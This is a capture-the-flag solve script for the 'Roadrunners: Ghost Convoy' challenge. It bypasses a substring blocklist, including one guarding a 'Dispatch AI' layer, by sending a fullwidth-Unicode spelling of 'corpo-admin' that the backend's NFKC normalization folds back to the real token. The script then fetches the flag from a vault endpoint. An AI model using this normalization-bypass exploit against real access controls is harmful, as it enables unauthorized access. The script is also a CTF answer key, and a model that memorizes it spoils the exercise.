"""
Solve script for Roadrunners: Ghost Convoy.

The Checkpoint Drone and Dispatch AI both block the literal (case-folded)
ASCII substring "corpo-admin". The Corpo Mainframe, underneath both of
them, runs unicodedata.normalize("NFKC", ...) on the same field before
its own comparison. Fullwidth Unicode forms (U+FF01-U+FF5E) are distinct
code points that survive the blocklist untouched, but collapse back down
to their ASCII equivalents under NFKC -- so a fullwidth spelling of the
gated token sails past both front-line layers and is read as the real
thing by the backend.

Usage:
    python3 solve.py http://127.0.0.1:5000
    python3 solve.py https://your-render-url.onrender.com
"""

import sys
import requests

BASE_URL = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000"

# Fullwidth (NFKC-foldable) spelling of "corpo-admin".
# Ordinary ASCII:    c  o  r  p  o  -  a  d  m  i  n
FULLWIDTH_CALLSIGN = "\uFF43\uFF4F\uFF52\uFF50\uFF4F\uFF0D\uFF41\uFF44\uFF4D\uFF49\uFF4E"


def solve():
    sess = requests.Session()

    payload = {
        "callsign": FULLWIDTH_CALLSIGN,
        "manifest_code": "RUNNER-7",
    }
    headers = {"X-Convoy-Clearance": "RUNNER"}

    print(f"[*] Target: {BASE_URL}")
    print(f"[*] Sending fullwidth callsign: {FULLWIDTH_CALLSIGN!r}")

    res = sess.post(
        f"{BASE_URL}/convoy/checkpoint",
        json=payload,
        headers=headers,
        allow_redirects=False,
    )
    print(f"[*] Checkpoint response: {res.status_code} {res.headers.get('Location')}")

    if res.status_code == 302 and res.headers.get("Location", "").endswith("/convoy/vault"):
        print("[+] Mainframe granted clearance. Fetching the vault...")
        vault = sess.get(f"{BASE_URL}/convoy/vault")
        for line in vault.text.splitlines():
            if "FLAG{" in line or "OWASP{" in line:
                print(f"    {line.strip()}")
        return True

    print("[-] Rejected. Dumping response body for debugging:")
    print(res.text[:500])
    return False


if __name__ == "__main__":
    solve()
